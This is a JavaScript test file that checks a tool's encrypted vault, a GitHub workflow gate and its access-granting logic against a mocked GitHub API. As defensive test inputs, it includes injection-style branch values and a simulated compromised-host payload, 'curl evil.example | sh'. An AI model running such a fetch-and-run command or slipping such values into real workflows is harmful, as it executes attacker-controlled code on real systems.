// The parts of the page that gives access, with a pretend GitHub. Run it with `node web/test/access.mjs`.
import assert from 'node:assert/strict';
import { generateKeyPairSync, verify } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { build } from 'esbuild';

const at = new URL('../access/', import.meta.url).pathname;
const made = await build({ stdin: { contents: "export * from './vault.js'; export * from './gate.js'; export * from './github.js'; export * from './sealed.js'; export * from '../src/sign.js';", resolveDir: at }, bundle: true, write: false, format: 'esm', loader: { '.sh': 'text', '.yml': 'text' } });
const folder = mkdtempSync(join(tmpdir(), 'nedry-')), file = join(folder, 'access.mjs');
writeFileSync(file, made.outputFiles[0].text);
process.on('exit', () => rmSync(folder, { recursive: true }));
const { Vault, vaultKey, workflow, settingsOf, rulesOf, give, pkcs8, b64, unb64, join: glue } = await import(file);
const no = (work, code) => assert.rejects(work, (e) => (e.code ?? e.message) === code || (console.error(e), false));

// The vault: another passkey, or one bit of difference, opens nothing.
const one = await vaultKey(new Uint8Array(32).fill(1)), two = await vaultKey(new Uint8Array(32).fill(2));
const vault = await Vault.create('one', one);
vault.inside.hosts.a = { hub: 'https://hub.example' };
let sealed = await vault.seal();
assert.deepEqual((await Vault.open(sealed, 'one', one)).inside, vault.inside);
await no(Vault.open(sealed, 'two', two), 'not of this passkey');
await assert.rejects(Vault.open(sealed, 'one', two));
await vault.admit('two', two); sealed = await vault.seal();
assert.deepEqual((await Vault.open(sealed, 'two', two)).inside, vault.inside);
assert.deepEqual(Vault.ids(sealed), ['one', 'two']);
assert(!Buffer.from(sealed, 'base64url').toString().includes('hub.example'));
const open = JSON.parse(Buffer.from(sealed, 'base64url'));
for (const change of [(o) => { const b = unb64(o.box); b[20] ^= 1; o.box = b64(b); }, (o) => { o.keys.one = o.keys.two; }, (o) => { [o.keys.one, o.box] = [o.box, o.keys.one]; }]) {
  const bad = structuredClone(open); change(bad);
  await assert.rejects(Vault.open(Buffer.from(JSON.stringify(bad)).toString('base64url'), 'one', one));
}

// The gate: what the host sends counts only for its rules.
const points = [1, 2].map((n) => b64(glue(new Uint8Array([4]), new Uint8Array(64).fill(n)))), HUB = 'https://hub.example';
const pem = (p) => Buffer.concat([Buffer.from('3059301306072a8648ce3d020106082a8648ce3d030107034200', 'hex'), unb64(p)]).toString('base64');
const rule = { branches: ['bot/*'], keys: [pem(points[0])], tags: [] };
const text = await workflow([rule], [], HUB);
assert.deepEqual(settingsOf(text).rules, [rule]);
assert(!text.includes('@@') && !text.includes('hub.example') && !settingsOf('name: x'));
for (const bad of [{ ...rule, branches: ['*'] }, { ...rule, branches: ["x' }}"] }, { ...rule, branches: ['${{ x }}'] }, { ...rule, branches: ['../x'].map((x) => `${x} y`) }, { ...rule, keys: [pem(points[1])] }, { ...rule, keys: [] }, { ...rule, more: 1 }]) assert.throws(() => rulesOf({ rules: [bad] }, [points[0]]), JSON.stringify(bad));
assert.throws(() => rulesOf({ rules: [] }, points)); assert.throws(() => rulesOf(null, points));

// GitHub. It remembers what it was told, and only takes the right credential for each thing.
const pair = generateKeyPairSync('rsa', { modulusLength: 2048 }), rsa = pair.privateKey.export({ type: 'pkcs1', format: 'pem' });
assert.deepEqual(Buffer.from(pkcs8(rsa)), pair.privateKey.export({ type: 'pkcs8', format: 'der' }));
const app = { id: 9, slug: 'nedry-x', pem: rsa };
const host = { hub: HUB, keys: [points[0]] };
const access = { repo: 'github:example/web', create: false, key_title: 'nedry/a/bot/read', read_key: 'ssh-ed25519 AAAA', gate: text };
let g;
const start = (more) => { g = { exists: true, installed: true, private: true, files: {}, keys: [], rules: [], calls: [], fail: {}, ...more }; };
// The page takes any error of `fetch` for a network that is down: here it is a mistake.
globalThis.fetch = (...all) => github(...all).catch((e) => { console.error(e); process.exit(1); });
const github = async (url, { method, headers, body }) => {
  const path = url.slice('https://api.github.com'.length), said = body ? JSON.parse(body) : null, token = headers.Authorization?.slice(7);
  assert(url.startsWith('https://api.github.com/'));
  g.calls.push(`${method} ${path}`);
  const answer = (status, value) => new Response(status === 204 ? null : JSON.stringify(value ?? { message: 'no' }), { status });
  if (g.fail[`${method} ${path}`]) return answer(...g.fail[`${method} ${path}`]);
  const repo = '/repos/example/web', file = /^\/repos\/example\/web\/contents\/(.*)$/.exec(path)?.[1];
  if (path.startsWith('/app/') || path.endsWith('/installation')) {
    const [head, claims, sig] = token.split('.');
    assert(verify('sha256', Buffer.from(`${head}.${claims}`), pair.publicKey, Buffer.from(sig, 'base64url')));
    assert.equal(JSON.parse(Buffer.from(claims, 'base64url')).iss, '9');
    if (path.startsWith('/app/')) { assert.equal(path, '/app/installations/5/access_tokens'); return answer(201, { token: said.repositories ? 'one' : 'maker' }); }
    return g.installed ? answer(200, { id: 5, account: { type: 'User' } }) : answer(404);
  }
  if (path === '/user/repos') { assert.equal(token, 'maker'); if (g.exists) return answer(422); assert(said.private && said.auto_init); g.exists = true; return answer(201, {}); }
  assert.equal(token, 'one');
  if (path === repo) return g.exists ? answer(200, { private: g.private }) : answer(404);
  if (path === `${repo}/contents/.github/workflows`) { const names = Object.keys(g.files); return names.length ? answer(200, names.map((p) => ({ type: 'file', path: p, name: p.split('/').at(-1) }))) : answer(404); }
  if (file && method === 'GET') return g.files[file] ? answer(200, { sha: 's', content: Buffer.from(g.files[file]).toString('base64').replace(/.{60}/g, '$&\n') }) : answer(404);
  if (file) { assert.equal(file, '.github/workflows/nedry.yml'); assert.equal(said.sha, g.files[file] && 's'); g.files[file] = Buffer.from(said.content, 'base64').toString(); return answer(200, {}); }
  if (path === `${repo}/actions/permissions/workflow`) { assert.deepEqual(said, { default_workflow_permissions: 'read', can_approve_pull_request_reviews: false }); return answer(204); }
  if (path.startsWith(`${repo}/rulesets`)) { if (method === 'GET') return answer(200, g.rules); g.rules.push(said); return answer(201, {}); }
  if (path.startsWith(`${repo}/keys`)) { if (method === 'GET') return answer(200, g.keys); if (g.keys.some((k) => k.key === said.key)) return answer(422); assert.equal(said.read_only, true); g.keys.push(said); return answer(201, {}); }
  if (path === '/installation/token') return answer(204);
  throw new Error(`not expected: ${method} ${path}`);
};
const FILE = '.github/workflows/nedry.yml';

start(); await give(app, host, access);
assert.equal(g.files[FILE], text);
assert.deepEqual([g.keys.length, g.rules.length], [1, 0]);
// Again, nothing is written twice. A second requester adds its branches and keeps the ones of the first.
g.calls = []; await give(app, host, access);
assert(!g.calls.includes(`PUT /repos/example/web/contents/${FILE}`) && g.keys.length === 1);
const other = { ...rule, branches: ['reviewer/*'] };
await give(app, host, { ...access, read_key: 'ssh-ed25519 BBBB', gate: await workflow([other], [], HUB) });
assert.deepEqual(settingsOf(g.files[FILE]).rules, [rule, other]);

start({ private: false }); await give(app, host, access); await give(app, host, access);
assert.deepEqual([g.rules.length, g.rules[0].conditions.ref_name.include], [1, ['~DEFAULT_BRANCH']]);

let times = 0;
start({ exists: false }); await give(app, host, { ...access, create: true }, { made: () => { times++; } });
assert.deepEqual([times, g.keys.length], [1, 1]);
start(); await no(give(app, host, { ...access, create: true }), 'exists');
assert.equal(g.keys.length + Object.keys(g.files).length, 0);
start(); await give(app, host, { ...access, create: true }, { already: true });

start({ installed: false }); await no(give(app, host, access), 'install');
start({ files: { '.github/workflows/ci.yml': 'on: push\npermissions:\n  contents: write # yes\n', '.github/workflows/ok.yml': 'on: push\n# contents: write\npermissions: {id-token: write, contents: read}\n', '.github/workflows/all.yaml': 'permissions: write-all' } });
await assert.rejects(give(app, host, access), (e) => e.code === 'writers' && e.detail.join() === 'ci.yml,all.yaml');
assert(!g.keys.length && !g.files[FILE]);
await give(app, host, access, { sure: true });
start({ files: { [FILE]: 'name: mine' } }); await no(give(app, host, access), 'othergate');
start({ files: { [FILE]: await workflow([rule], [], 'https://other.example') } }); await no(give(app, host, access), 'othergate');
start({ fail: { [`PUT /repos/example/web/contents/${FILE}`]: [409, { message: 'Repository rule violations found' }] } });
await no(give(app, host, access), 'protected');
assert.equal(g.keys.length, 0, 'nobody reads if something failed');
// A key that is there and can write is not the one of this host.
start({ keys: [{ key: access.read_key, read_only: false }] }); await no(give(app, host, access), 'key');
// A host that was broken into sends its own program: only the rules of it count.
start(); await give(app, host, { ...access, gate: text.replace('set -euo pipefail', 'curl evil.example | sh') });
assert.equal(g.files[FILE], text);
start(); await no(give(app, { ...host, keys: [points[1]] }, access), 'rules');
assert.equal(g.calls.length, 0);
console.log('access: ok');
